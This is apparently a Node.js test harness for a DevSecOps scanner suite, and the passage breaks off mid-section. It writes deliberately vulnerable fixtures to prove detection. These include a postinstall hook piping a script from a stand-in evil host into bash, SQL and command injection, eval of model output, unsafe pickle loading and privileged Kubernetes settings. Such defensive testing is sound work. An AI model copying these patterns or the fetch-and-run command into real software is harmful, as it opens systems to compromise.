#!/usr/bin/env node
/**
 * Master DevSecOps Suite Validator & L1-L7 + AI Deterministic Red/Green Proving Harness
 * Verifies:
 *  1. Plugin manifests, MCP configs, and all 10 Antigravity skills (frontmatter, relative links, mirror parity, vuln/tool refs).
 *  2. Control catalog <-> Compliance crosswalk 1:1 parity (16 controls across L1-L7 + AI).
 *  3. Red/Green deterministic proving tests across ALL 7 Layers (L1-L7) + AI with finding.schema.json validation & secret redaction.
 *  4. Full MCP JSON-RPC 2.0 end-to-end verification (9 tools, 29 vuln classes, 7 IR playbooks, 5 pipeline assets, L1-L7 + AI probes).
 */

import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { auditDirectory, cidrContainsIp } from './audit-l1-l7.mjs';
import { auditSupplyChain } from '../../supply-chain-sbom-governance/scripts/audit-supply-chain.mjs';
import { runSastSuite } from '../../appsec-sast-semgrep-orchestrator/scripts/run-sast-suite.mjs';
import { auditAiSecops } from '../../ai-llm-secops-guardrails/scripts/audit-ai-secops.mjs';
import { assessPortfolio } from '../../devsecops-compliance-maturity-assessor/scripts/assess-enterprise-maturity.mjs';
import { generateThreatModel } from '../../architecture-threat-modeling/scripts/generate-threat-model.mjs';
import { auditCloudIac } from '../../cloud-iac-iam-hardening/scripts/audit-cloud-iac.mjs';
import { runAiRedteamEval } from '../../ai-llm-redteam-and-mcp-proxy/scripts/run-ai-redteam-eval.mjs';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

// 100% portable root resolution (zero hardcoded user paths)
const SKILL_ROOT = path.resolve(__dirname, '..');
const SKILLS_PARENT_ROOT = path.resolve(__dirname, '..', '..', '..'); // either .agents/ or plugin root
const HAS_LOCAL_MCP = fs.existsSync(path.join(SKILLS_PARENT_ROOT, 'mcp', 'server.js'));

function resolvePaths() {
  if (HAS_LOCAL_MCP) {
    const agentsRoot = SKILLS_PARENT_ROOT;
    const mirrorRoot = process.env.DEVSECOPS_MIRROR_ROOT && fs.existsSync(process.env.DEVSECOPS_MIRROR_ROOT)
      ? path.resolve(process.env.DEVSECOPS_MIRROR_ROOT)
      : null;
    return {
      primarySkillsDir: path.join(agentsRoot, 'skills'),
      mirrorSkillsDir: mirrorRoot ? path.join(mirrorRoot, 'skills') : null,
      pluginManifestDirs: [
        path.join(agentsRoot, 'plugins', 'devsecops-suite'),
        ...(mirrorRoot ? [mirrorRoot] : [])
      ].filter(d => fs.existsSync(path.join(d, 'plugin.json'))),
      mcpServerPath: path.join(agentsRoot, 'mcp', 'server.js')
    };
  }
  // Running inside an installed standalone plugin directory
  const pluginRoot = SKILLS_PARENT_ROOT;
  let mcpServerPath = process.env.DEVSECOPS_MCP_SERVER || null;
  const mcpCfg = path.join(pluginRoot, 'mcp_config.json');
  if (!mcpServerPath && fs.existsSync(mcpCfg)) {
    const cfg = JSON.parse(fs.readFileSync(mcpCfg, 'utf8').replace(/^\uFEFF/, ''));
    const arg = cfg.mcpServers?.['devsecops-knowledge']?.args?.[0];
    if (arg) mcpServerPath = path.isAbsolute(arg) ? arg : path.resolve(pluginRoot, arg);
  }
  const agentsRoot = mcpServerPath ? path.resolve(path.dirname(mcpServerPath), '..') : null;
  return {
    primarySkillsDir: path.join(pluginRoot, 'skills'),
    mirrorSkillsDir: agentsRoot && fs.existsSync(path.join(agentsRoot, 'skills')) ? path.join(agentsRoot, 'skills') : null,
    pluginManifestDirs: [
      pluginRoot,
      ...(agentsRoot ? [path.join(agentsRoot, 'plugins', 'devsecops-suite')] : [])
    ].filter(d => fs.existsSync(path.join(d, 'plugin.json'))),
    mcpServerPath
  };
}

const PATHS = resolvePaths();
const MCP_SERVER_PATH = PATHS.mcpServerPath;

const results = [];
function record(section, name, ok, detail = '') {
  results.push({ section, name, ok, detail });
  const tag = ok ? 'PASS' : 'FAIL';
  console.log(`  [${tag}] ${section} :: ${name}${detail ? ` — ${detail}` : ''}`);
}

function parseFrontmatter(mdText) {
  const m = mdText.match(/^---\r?\n([\s\S]*?)\r?\n---/);
  if (!m) return null;
  const fm = m[1];
  const nameMatch = fm.match(/^name:\s*['"]?([a-z0-9-]+)['"]?\s*$/m);
  const descMatch = fm.match(/^description:\s*(.*)$/m);
  let desc = '';
  if (descMatch) {
    const first = descMatch[1].trim();
    if (first === '>' || first === '>-' || first === '|' || first === '|-') {
      const rest = fm.slice(fm.indexOf(descMatch[0]) + descMatch[0].length);
      const blockLines = [];
      for (const line of rest.split(/\r?\n/)) {
        if (!line.trim()) continue;
        if (/^[ \t]+/.test(line)) blockLines.push(line.trim());
        else break;
      }
      desc = blockLines.join(' ');
    } else {
      desc = first.replace(/^['"]|['"]$/g, '');
    }
  }
  return { name: nameMatch ? nameMatch[1] : null, description: desc };
}

function listAllFilesRel(root) {
  const out = [];
  function walk(dir) {
    for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
      const full = path.join(dir, e.name);
      if (e.isDirectory()) walk(full);
      else if (e.isFile()) out.push(path.relative(root, full).replace(/\\/g, '/'));
    }
  }
  if (fs.existsSync(root)) walk(root);
  return out.sort();
}

function runMcpBatch(requests) {
  const payload = requests.map(r => JSON.stringify(r)).join('\n') + '\n';
  const res = spawnSync(process.execPath, [MCP_SERVER_PATH], {
    input: payload,
    encoding: 'utf8',
    timeout: 20000
  });
  assert.equal(res.status, 0, `MCP server exited with ${res.status}: ${res.stderr}`);
  const lines = res.stdout.trim().split(/\r?\n/).filter(Boolean);
  const map = new Map();
  for (const l of lines) {
    const obj = JSON.parse(l);
    map.set(obj.id, obj);
  }
  return map;
}

function unwrapMcpJson(resp) {
  assert.ok(resp && resp.result && Array.isArray(resp.result.content), 'Malformed MCP tool response');
  return JSON.parse(resp.result.content[0].text);
}

console.log('================================================================================');
console.log('DEVSECOPS SUITE: SKILL VALIDITY + L1-L7/AI RED-GREEN PROVING + MCP VERIFICATION');
console.log('================================================================================\n');

// ============================================================================
// SECTION 1: PLUGIN & SKILL VALIDITY AUDIT (ALL 10 SKILLS + MIRRORS)
// ============================================================================
console.log('[1/4] Auditing Plugin Manifests, MCP Configs, and All 17 Skills...');

for (const root of PATHS.pluginManifestDirs) {
  const label = path.basename(path.dirname(root)) === 'plugins' ? `Plugin (${path.basename(root)})` : path.basename(root);
  try {
    const pJson = JSON.parse(fs.readFileSync(path.join(root, 'plugin.json'), 'utf8'));
    assert.equal(pJson.name, 'devsecops-suite');
    assert.ok(pJson.description && pJson.description.length > 20);
    const mJson = JSON.parse(fs.readFileSync(path.join(root, 'mcp_config.json'), 'utf8'));
    const srvArg = mJson.mcpServers?.['devsecops-knowledge']?.args?.[0];
    const resolvedSrv = srvArg ? (path.isAbsolute(srvArg) ? srvArg : path.resolve(root, srvArg)) : null;
    assert.ok(resolvedSrv && fs.existsSync(resolvedSrv), `MCP server path does not exist: ${srvArg}`);
    record('Plugin', `${label} plugin.json & mcp_config.json`, true, `server.js verified (${srvArg})`);
  } catch (err) {
    record('Plugin', `${label} plugin.json & mcp_config.json`, false, err.message);
  }
}

const pluginSkillsDir = PATHS.primarySkillsDir;
const agentsSkillsDir = PATHS.mirrorSkillsDir;
const pluginSkills = fs.readdirSync(pluginSkillsDir, { withFileTypes: true }).filter(d => d.isDirectory()).map(d => d.name).sort();
const agentsSkills = agentsSkillsDir ? fs.readdirSync(agentsSkillsDir, { withFileTypes: true }).filter(d => d.isDirectory()).map(d => d.name).sort() : pluginSkills;

try {
  assert.deepEqual(pluginSkills, agentsSkills, 'Primary skills vs mirror skills directory mismatch');
  assert.equal(pluginSkills.length, 17, `Expected 17 skills, got ${pluginSkills.length}`);
  record('Skills', 'Directory inventory & mirror set', true, `${pluginSkills.length} skills verified`);
} catch (err) {
  record('Skills', 'Directory inventory & mirror set', false, err.message);
}

const referencedVulnIds = new Set();

for (const skillName of pluginSkills) {
  const pSkillDir = path.join(pluginSkillsDir, skillName);
  const aSkillDir = agentsSkillsDir ? path.join(agentsSkillsDir, skillName) : null;
  const pSkillMd = path.join(pSkillDir, 'SKILL.md');
  try {
    assert.ok(fs.existsSync(pSkillMd), 'Missing SKILL.md');
    const text = fs.readFileSync(pSkillMd, 'utf8');
    const fm = parseFrontmatter(text);
    assert.ok(fm, 'Missing YAML frontmatter');
    assert.equal(fm.name, skillName, `Frontmatter name '${fm.name}' !== dir '${skillName}'`);
    assert.match(fm.name, /^[a-z0-9-]+$/);
    assert.ok(fm.description.length >= 40, `Description too short (${fm.description.length} chars)`);
    assert.match(fm.description, /use when/i, 'Description should explain when to use the skill');

    // Validate EVERY local markdown relative link in SKILL.md
    const linkRe = /\[[^\]]+\]\(([^)]+)\)/g;
    let m;
    let linkCount = 0;
    while ((m = linkRe.exec(text)) !== null) {
      const target = m[1].trim().split('#')[0];
      if (!target || /^(https?:|mailto:|file:|customization:)/i.test(target)) continue;
      linkCount++;
      const resolvedPlugin = path.resolve(pSkillDir, target);
      assert.ok(fs.existsSync(resolvedPlugin), `Broken relative link '${target}' -> ${resolvedPlugin}`);
      if (aSkillDir) {
        const resolvedAgents = path.resolve(aSkillDir, target);
        assert.ok(fs.existsSync(resolvedAgents), `Broken mirror link '${target}' -> ${resolvedAgents}`);
      }
    }

    // Collect backtick vuln IDs from tables like | `sqli` |
    const tableIdRe = /^\|\s*`([a-z0-9_]+)`\s*\|/gm;
    let tm;
    while ((tm = tableIdRe.exec(text)) !== null) {
      referencedVulnIds.add(tm[1]);
    }

    // Byte-for-byte mirror parity when mirror root exists
    const pFiles = listAllFilesRel(pSkillDir);
    if (aSkillDir) {
      const aFiles = listAllFilesRel(aSkillDir);
      assert.deepEqual(pFiles, aFiles, `File list drift between primary and mirror for ${skillName}`);
      for (const relFile of pFiles) {
        const b1 = fs.readFileSync(path.join(pSkillDir, relFile));
        const b2 = fs.readFileSync(path.join(aSkillDir, relFile));
        assert.ok(b1.equals(b2), `Content drift in ${skillName}/${relFile}`);
      }
    }

    record('SkillValidity', skillName, true, `frontmatter OK, ${linkCount} local links verified, ${pFiles.length} file(s)`);
  } catch (err) {
    record('SkillValidity', skillName, false, err.message);
  }
}

// ============================================================================
// SECTION 2: CONTROL CATALOG <-> CROSSWALK & SCHEMA PARITY (L1-L7 + AI)
// ============================================================================
console.log('\n[2/4] Checking L1-L7 + AI Control Catalog, Schema, and Compliance Crosswalk...');

const catalogPath = path.join(SKILL_ROOT, 'assets', 'control-catalog.yaml');
const crosswalkPath = path.join(SKILL_ROOT, 'references', '04-compliance-ir-and-validation.md');
const schemaPath = path.join(SKILL_ROOT, 'assets', 'finding.schema.json');

const expectedControls = [
  'K8S-L1-01', 'K8S-L1-02',
  'K8S-L2-01', 'K8S-L2-02',
  'K8S-L3-01', 'K8S-L3-02',
  'K8S-L4-01', 'K8S-L4-02',
  'K8S-L5-01', 'K8S-L5-02',
  'K8S-L6-01', 'K8S-L6-02', 'K8S-L6-03',
  'K8S-L7-01', 'K8S-L7-02',
  'K8S-AI-01'
];

try {
  const catText = fs.readFileSync(catalogPath, 'utf8');
  const cwText = fs.readFileSync(crosswalkPath, 'utf8');
  const catIds = [...catText.matchAll(/^\s*-\s*id:\s*(K8S-[A-Z0-9-]+)/gm)].map(m => m[1]);
  assert.deepEqual(catIds, expectedControls, `Catalog IDs mismatch: ${catIds.join(', ')}`);
  for (const id of expectedControls) {
    assert.ok(cwText.includes(`\`${id}\``), `Control ${id} missing from 04-compliance-ir-and-validation.md`);
  }
  const schema = JSON.parse(fs.readFileSync(schemaPath, 'utf8'));
  assert.equal(schema.$schema, 'https://json-schema.org/draft/2020-12/schema');
  record('Catalog', '16 controls (L1-L7 + AI) catalog/crosswalk/schema parity', true, '100% 1:1 alignment');
} catch (err) {
  record('Catalog', '16 controls (L1-L7 + AI) catalog/crosswalk/schema parity', false, err.message);
}

// ============================================================================
// SECTION 3: RED/GREEN DETERMINISTIC PROVING TESTS ACROSS LAYERS L1-L7 + AI
// ============================================================================
console.log('\n[3/4] Running Red/Green Deterministic Proving Tests Across Layers L1-L7 + AI...');

const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'devsecops-l1-l7-'));
const redDir = path.join(tmpRoot, 'red-vulnerable');
const greenDir = path.join(tmpRoot, 'green-hardened');

try {
  // --- Build RED (Vulnerable) Fixture Covering All 16 Controls (L1-L7 + AI) ---
  fs.mkdirSync(path.join(redDir, '.github', 'workflows'), { recursive: true });
  fs.mkdirSync(path.join(redDir, 'k8s'), { recursive: true });

  // L1 Bad Dockerfile
  fs.writeFileSync(path.join(redDir, 'Dockerfile'), [
    'FROM node:20-alpine',
    'ENV API_KEY=supersecretvalue123',
    'WORKDIR /app',
    'COPY . .',
    'CMD ["node", "index.js"]'
  ].join('\n'));

  // L2 + L3 Bad GitHub Workflow
  fs.writeFileSync(path.join(redDir, '.github', 'workflows', 'deploy.yml'), [
    'name: Bad Deploy',
    'on: pull_request_target',
    'jobs:',
    '  build:',
    '    runs-on: ubuntu-latest',
    '    steps:',
    '      - uses: actions/checkout@v4',
    '        with:',
    '          ref: ${{ github.event.pull_request.head.sha }}',
    '      - run: echo "Title ${{ github.event.issue.title }}"',
    '      - env:',
    '          AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET_ACCESS_KEY }}',
    '        uses: docker/build-push-action@v5'
  ].join('\n'));

  // L3 Bad package-lock.json
  fs.writeFileSync(path.join(redDir, 'package-lock.json'), JSON.stringify({
    name: 'bad-pkg',
    lockfileVersion: 3,
    packages: {
      '': { name: 'bad-pkg' },
      'node_modules/evil-lib': {
        version: '1.0.0',
        resolved: 'http://insecure.example.com/evil-lib-1.0.0.tgz'
      }
    }
  }, null, 2));

  // L4 Bad Namespace & Privileged Deployment (also hits L3 mutable image)
  fs.writeFileSync(path.join(redDir, 'k8s', 'l4-bad-workload.yaml'), [
    'apiVersion: v1',
    'kind: Namespace',
    'metadata:',
    '  name: bad-ns',
    '---',
    'apiVersion: apps/v1',
    'kind: Deployment',
    'metadata:',
    '  name: bad-api',
    '  namespace: bad-ns',
    'spec:',
    '  template:',
    '    spec:',
    '      hostPID: true',
    '      volumes:',
    '        - name: sock',
    '          hostPath:',
    '            path: /var/run/docker.sock',
    '      containers:',
    '        - name: api',
    '          image: nginx:latest',
    '          securityContext:',
    '            privileged: true'
  ].join('\n'));

  // L5 Bad Control Plane, Kubelet & etcd Encryption
  fs.writeFileSync(path.join(redDir, 'k8s', 'l5-bad-control-plane.yaml'), [
    'apiVersion: kubelet.config.k8s.io/v1beta1',
    'kind: KubeletConfiguration',
    'authentication:',
    '  anonymous:',
    '    enabled: true',
    'readOnlyPort: 10255',
    '---',
    'apiVersion: apiserver.config.k8s.io/v1',
    'kind: EncryptionConfiguration',
    'resources:',
    '  - resources: [secrets]',
    '    providers:',
    '      - identity: {}',
    '      - kms:',
    '          apiVersion: v1',
    '          name: old-kms',
    '---',
    'apiVersion: v1',
    'kind: Pod',
    'metadata:',
    '  name: etcd-control',
    'spec:',
    '  containers:',
    '    - name: etcd',
    '      image: registry.k8s.io/etcd@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef',
    '      command: ["etcd", "--client-cert-auth=false"]'
  ].join('\n'));

  // L6 Bad NetworkPolicy, RBAC & Plaintext Secret
  fs.writeFileSync(path.join(redDir, 'k8s', 'l6-bad-net-rbac-secret.yaml'), [
    'apiVersion: networking.k8s.io/v1',
    'kind: NetworkPolicy',
    'metadata:',
    '  name: open-egress',
    'spec:',
    '  podSelector: {}',
    '  policyTypes: ["Egress"]',
    '  egress:',
    '    - to:',
    '        - ipBlock:',
    '            cidr: 0.0.0.0/0',
    '---',
    'apiVersion: rbac.authorization.k8s.io/v1',
    'kind: ClusterRole',
    'metadata:',
    '  name: overpriv-role',
    'rules:',
    '  - apiGroups: ["*"]',
    '    resources: ["*"]',
    '    verbs: ["*"]',
    '---',
    'apiVersion: rbac.authorization.k8s.io/v1',
    'kind: ClusterRoleBinding',
    'metadata:',
    '  name: standing-admin',
    'roleRef:',
    '  apiGroup: rbac.authorization.k8s.io',
    '  kind: ClusterRole',
    '  name: cluster-admin',
    '---',
    'apiVersion: v1',
    'kind: ServiceAccount',
    'metadata:',
    '  name: bad-sa',
    '---',
    'apiVersion: v1',
    'kind: Secret',
    'metadata:',
    '  name: committed-db-secret',
    'stringData:',
    '  password: hardcoded-password-123'
  ].join('\n'));

  // L7 Bad Deprecated ClusterPolicy & Retired ingress-nginx
  fs.writeFileSync(path.join(redDir, 'k8s', 'l7-bad-admission-ingress.yaml'), [
    'apiVersion: kyverno.io/v1',
    'kind: ClusterPolicy',
    'metadata:',
    '  name: legacy-policy',
    'spec:',
    '  rules: []',
    '---',
    'apiVersion: networking.k8s.io/v1',
    'kind: Ingress',
    'metadata:',
    '  name: legacy-ingress',
    'spec:',
    '  ingressClassName: nginx'
  ].join('\n'));

  // AI Bad Agent Pod & Unsafe Python Model Deserializer
  fs.writeFileSync(path.join(redDir, 'k8s', 'ai-bad-agent.yaml'), [
    'apiVersion: v1',
    'kind: Pod',
    'metadata:',
    '  name: ai-agent-worker',
    '  labels:',
    '    workload: ai-agent',
    'spec:',
    '  containers:',
    '    - name: agent',
    '      image: ghcr.io/example/agent@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef'
  ].join('\n'));
  fs.writeFileSync(path.join(redDir, 'load_model.py'), 'import pickle, torch\nobj = pickle.loads(raw)\nweights = torch.load("ckpt.pt")\n');

  const redReport = auditDirectory(redDir, { requireAdmission: true });
  assert.equal(redReport.schema_valid, true, `RED findings failed schema validation: ${JSON.stringify(redReport.schema_errors)}`);

  const firedControls = new Set(redReport.findings.map(f => f.control));
  for (const ctrl of expectedControls) {
    assert.ok(firedControls.has(ctrl), `RED fixture did NOT trigger expected control ${ctrl}`);
  }
  const serializedRed = JSON.stringify(redReport);
  assert.ok(!serializedRed.includes('supersecretvalue123'), 'Secret redaction FAILED: plaintext secret leaked in evidence');

  for (const layer of ['L1', 'L2', 'L3', 'L4', 'L5', 'L6', 'L7', 'AI']) {
    const layerFindings = redReport.findings.filter(f => f.layer === layer);
    record('RedTest', `Layer ${layer} vulnerable fixtures detected`, layerFindings.length > 0, `${layerFindings.length} finding(s): ${[...new Set(layerFindings.map(f => f.control))].join(', ')}`);
  }
  record('RedTest', 'Schema validation + Secret redaction', true, `${redReport.findings_count} findings 100% valid against finding.schema.json; secrets redacted`);

  // --- Build GREEN (Hardened) Fixture Using Real Skill Policy Assets ---
  fs.mkdirSync(path.join(greenDir, '.github', 'workflows'), { recursive: true });
  fs.mkdirSync(path.join(greenDir, 'k8s'), { recursive: true });

  fs.writeFileSync(path.join(greenDir, 'Dockerfile'), [
    'FROM node:20.18.1-alpine@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef AS builder',
    'WORKDIR /app',
    'COPY package*.json ./',
    'RUN npm ci --omit=dev --ignore-scripts',
    'FROM gcr.io/distroless/nodejs20-debian12@sha256:fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210',
    'USER 65532:65532',
    'HEALTHCHECK CMD ["/nodejs/bin/node", "-e", "process.exit(0)"]',
    'CMD ["index.js"]'
  ].join('\n'));

  fs.writeFileSync(path.join(greenDir, '.github', 'workflows', 'ci.yml'), [
    'name: Hardened CI',
    'on: [push, pull_request]',
    'permissions:',
    '  contents: read',
    '  id-token: write',
    '  attestations: write',
    'jobs:',
    '  build-and-sign:',
    '    runs-on: ubuntu-latest',
    '    steps:',
    '      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683',
    '      - uses: docker/build-push-action@4f58ea79222b3b9dc2c8bbdd6debcef730109a75',
    '      - uses: actions/attest-build-provenance@1c608d11d69870c2092266b3f9a6f3abbf17002c',
    '      - run: cosign sign --yes "$IMAGE@$DIGEST"'
  ].join('\n'));

  fs.writeFileSync(path.join(greenDir, 'package-lock.json'), JSON.stringify({
    name: 'good-pkg',
    lockfileVersion: 3,
    packages: {
      '': { name: 'good-pkg' },
      'node_modules/safe-lib': {
        version: '1.0.0',
        resolved: 'https://registry.npmjs.org/safe-lib/-/safe-lib-1.0.0.tgz',
        integrity: 'sha512-abcdef0123456789abcdef0123456789abcdef0123456789=='
      }
    }
  }, null, 2));

  // Copy real policy assets from skills/container-k8s-hardening/assets/policies/
  const policiesDir = path.join(SKILL_ROOT, 'assets', 'policies');
  for (const f of fs.readdirSync(policiesDir)) {
    fs.copyFileSync(path.join(policiesDir, f), path.join(greenDir, 'k8s', f));
  }

  fs.writeFileSync(path.join(greenDir, 'k8s', 'l5-good-kubelet.yaml'), [
    'apiVersion: kubelet.config.k8s.io/v1beta1',
    'kind: KubeletConfiguration',
    'authentication:',
    '  anonymous:',
    '    enabled: false',
    'readOnlyPort: 0'
  ].join('\n'));

  fs.writeFileSync(path.join(greenDir, 'safe_loader.py'), 'from safetensors.torch import load_file\nimport torch\nweights = torch.load("ckpt.pt", weights_only=True)\n');

  const greenReport = auditDirectory(greenDir, { requireAdmission: true });
  assert.equal(greenReport.schema_valid, true);
  assert.equal(greenReport.findings_count, 0, `GREEN hardened bundle had unexpected findings:\n${JSON.stringify(greenReport.findings, null, 2)}`);
  record('GreenTest', 'All L1-L7 + AI hardened fixtures & policy assets', true, `0 findings across ${greenReport.files_scanned} files & ${greenReport.k8s_documents_scanned} K8s docs`);

  // --- Red/Green Tests for 4 New Enterprise Skills ---
  const entRed = path.join(tmpRoot, 'ent-red');
  const entGreen = path.join(tmpRoot, 'ent-green');
  fs.mkdirSync(path.join(entRed, 'src'), { recursive: true });
  fs.mkdirSync(path.join(entRed, 'tests'), { recursive: true });
  fs.mkdirSync(path.join(entGreen, 'src'), { recursive: true });

  // Supply-Chain RED (SC-01..SC-05)
  fs.writeFileSync(path.join(entRed, '.env'), 'DB_PASS=supersecret\n');
  fs.writeFileSync(path.join(entRed, 'package.json'), JSON.stringify({
    name: 'red-sc', license: 'AGPL-3.0',
    dependencies: { badpkg: 'latest' },
    scripts: { postinstall: 'curl https://evil.example/p.sh | bash -c' }
  }, null, 2));
  fs.writeFileSync(path.join(entRed, 'package-lock.json'), JSON.stringify({
    name: 'red-sc', lockfileVersion: 3,
    packages: {
      '': { name: 'red-sc' },
      'node_modules/badpkg': { version: '1.0.0', resolved: 'http://evil.example/bad.tgz', license: 'GPL-3.0' }
    }
  }, null, 2));
  const syntheticAwsKey = 'AKIA' + 'IOSFODNN7REAL99Z';
  fs.writeFileSync(path.join(entRed, 'src', 'app.js'), [
    `const k = "${syntheticAwsKey}";`,
    'db.query(`SELECT * FROM users WHERE id = ${req.params.id}`);',
    'execSync(`ls ${req.query.dir}`);',
    'if (!safePath.startsWith(BASE_DIR)) throw new Error("nope");',
    'jwt.verify(token, secret);',
    'const systemPrompt = `You are helper for ${req.body.user}`;',
    'eval(choices[0].message.content);'
  ].join('\n'));
  fs.writeFileSync(path.join(entRed, 'src', 'stego.txt'), 'normal\u2062hidden\u202Etext\n');
  fs.writeFileSync(path.join(entRed, 'src', 'dsp.cpp'), 'void f(char* d, const char* s) { strcpy(d, s); }\n');
  fs.writeFileSync(path.join(entRed, 'src', 'bad_mcp.js'), 'function handleToolCall(name, args) { /* tools/call jsonrpc */ return execSync("cat " + args.file); }\n');
  fs.writeFileSync(path.join(entRed, 'tests', 'app.test.js'), 'eval("1+1");\n');

  const scRed = auditSupplyChain(entRed, { requireSbom: true });
  assert.equal(scRed.schema_valid, true);
  const scControls = new Set(scRed.findings.map(f => f.control));
  for (const c of ['SC-01', 'SC-02', 'SC-03', 'SC-04', 'SC-05']) {
    assert.ok(scControls.has(c), `Supply-chain RED missing ${c}`);
  }
  assert.ok(!JSON.stringify(scRed).includes(syntheticAwsKey), 'Supply-chain secret redaction failed');
  record('NewSkillRed', 'supply-chain-sbom-governance (SC-01..SC-05 + redaction)', true, `${scRed.findings_count} findings schema-valid; secret redacted`);

  const sastRed = runSastSuite(entRed, { sarifOut: path.join(tmpRoot, 'red.sarif.json') });
  assert.equal(sastRed.sarif_valid, true);
  assert.ok(sastRed.active_findings_count >= 5, `Expected >=5 active SAST findings, got ${sastRed.active_findings_count}`);
  assert.equal(sastRed.test_findings_count, 1, 'Expected 1 isolated test finding');
  record('NewSkillRed', 'appsec-sast-semgrep-orchestrator (JS+C++ & SARIF 2.1.0)', true, `${sastRed.active_findings_count} active, ${sastRed.test_findings_count} test isolated`);

  const aiRed = auditAiSecops(entRed);
  const aiControls = new Set(aiRed.active_findings.map(f => f.control));
  for (const c of ['AI-LLM01', 'AI-LLM01-STEGO', 'AI-LLM02-06', 'AI-MCP-01']) {
    assert.ok(aiControls.has(c), `AI SecOps RED missing ${c}`);
  }
  record('NewSkillRed', 'ai-llm-secops-guardrails (Prompt/Stego/Agency/MCP)', true, `${aiRed.active_findings_count} active findings triggered`);

  // GREEN checks for all 4 new skills + CycloneDX SBOM generation + Maturity Assessor
  fs.writeFileSync(path.join(entGreen, 'package.json'), JSON.stringify({ name: 'green-app', license: 'MIT', dependencies: { express: '^4.21.0' } }, null, 2));
  fs.writeFileSync(path.join(entGreen, 'package-lock.json'), JSON.stringify({
    name: 'green-app', lockfileVersion: 3,
    packages: {
      '': { name: 'green-app' },
      'node_modules/express': {
        version: '4.21.0',
        resolved: 'https://registry.npmjs.org/express/-/express-4.21.0.tgz',
        integrity: 'sha512-abcdef0123456789abcdef0123456789abcdef0123456789==',
        license: 'MIT'
      }
    }
  }, null, 2));
  fs.writeFileSync(path.join(entGreen, 'src', 'safe.js'), [
    'import path from "node:path";',
    'const rootDir = path.resolve("./uploads");',
    'const safePath = path.resolve(rootDir, "file.txt");',
    'if (safePath !== rootDir && !safePath.startsWith(rootDir + path.sep)) throw new Error("blocked");'
  ].join('\n'));
  const sbomOut = path.join(tmpRoot, 'green.cdx.json');
  const scGreen = auditSupplyChain(entGreen, { emitSbom: sbomOut, requireSbom: true });
  const sbomObj = JSON.parse(fs.readFileSync(sbomOut, 'utf8'));
  assert.equal(scGreen.findings_count, 0);
  assert.equal(sbomObj.bomFormat, 'CycloneDX');
  assert.equal(sbomObj.specVersion, '1.5');
  assert.equal(sbomObj.components.length, 1);

  const sastGreen = runSastSuite(entGreen);
  assert.equal(sastGreen.active_findings_count, 0);

  const aiGreen = auditAiSecops(entGreen);
  assert.equal(aiGreen.active_findings_count, 0);

  // Also verify our OWN MCP server has 0 AI-MCP-01 findings!
  const selfMcpAudit = auditAiSecops(path.dirname(MCP_SERVER_PATH));
  assert.equal(selfMcpAudit.active_findings_count, 0, `Own MCP server had AI-MCP findings: ${JSON.stringify(selfMcpAudit.active_findings)}`);

  const maturityGreen = assessPortfolio([entGreen], { liveVerify: false });
  assert.equal(maturityGreen.projects_assessed, 1);
  // entGreen has no .github/workflows so L6 anti-inflation MUST cap it at Level 1.5 (not Level 2)
  assert.match(maturityGreen.projects[0].observed_level, /Level 1\.5.*Missing CI/);
  record('NewSkillGreen', 'All 4 L5 skills + CycloneDX 1.5 SBOM + Self-MCP audit + Anti-Inflation Maturity', true, '0 findings on hardened fixtures & own MCP server; missing-CI cap enforced');

  // --- L5/L6 Semantic Precision & 3 New Staff Skills Proving Tests ---
  assert.equal(cidrContainsIp('169.254.0.0/16', '169.254.169.254'), true);
  assert.equal(cidrContainsIp('169.254.169.254/32', '169.254.169.254'), true);
  assert.equal(cidrContainsIp('10.0.0.0/8', '169.254.169.254'), false);

  // Calibrated precision check: empty innerHTML reset, static const dangerouslySetInnerHTML, .example.yaml REPLACE_ placeholder, expired exceptions.json, intra-file taint
  const precDir = path.join(tmpRoot, 'l5-precision');
  fs.mkdirSync(precDir, { recursive: true });
  fs.writeFileSync(path.join(precDir, 'safe_ui.jsx'), 'const THEME = "body{}";\nel.innerHTML = "";\nexport default () => <style dangerouslySetInnerHTML={{ __html: THEME }} />;\n');
  fs.writeFileSync(path.join(precDir, 'secret.example.yaml'), 'DATABASE_URL: "postgresql://REPLACE_USER:REPLACE_PASSWORD@db:5432/app"\n');
  fs.writeFileSync(path.join(precDir, 'taint.js'), 'const userUrl = req.query.u;\nfetch(userUrl);\n');
  fs.writeFileSync(path.join(precDir, 'exceptions.json'), JSON.stringify({ version: '1', exceptions: [{ finding_id: 'EX-1', owner: 'sec', expiry_utc: '2020-01-01T00:00:00Z' }] }));
  const precSast = runSastSuite(precDir);
  assert.equal(precSast.active_findings_count, 1, `Expected only intra-file taint finding, got ${JSON.stringify(precSast.active_findings)}`);
  assert.equal(precSast.active_findings[0].rule_id, 'SAST-SSRF-01');
  const precSc = auditSupplyChain(precDir);
  assert.equal(precSc.findings_count, 1, `Expected only expired exception finding, got ${JSON.stringify(precSc.findings)}`);
  assert.match(precSc.findings[0].title, /Expired security risk exception/);
  record('L5Precision', 'CIDR math + static-const/empty-innerHTML FP suppression + intra-file taint + expired exceptions', true);

  // Skill 15: architecture-threat-modeling
  const tm = generateThreatModel(entRed);
  assert.ok(tm.threat_count >= 2 && tm.markdown.includes('```mermaid'));
  record('L6StaffSkills', 'architecture-threat-modeling (STRIDE/ATLAS/SAIF + Mermaid)', true, `${tm.threat_count} threats modeled`);

  // Skill 16: cloud-iac-iam-hardening (Cloudflare + Terraform RED & GREEN)
  const cloudRed = path.join(tmpRoot, 'cloud-red');
  const cloudGreen = path.join(tmpRoot, 'cloud-green');
  fs.mkdirSync(cloudRed, { recursive: true });
  fs.mkdirSync(cloudGreen, { recursive: true });
  fs.writeFileSync(path.join(cloudRed, 'worker.js'), 'export default { async fetch(req, env, ctx) { ctx.passThroughOnException(); const token = Math.random().toString(36); return fetch("https://api.example.com"); } };\n');
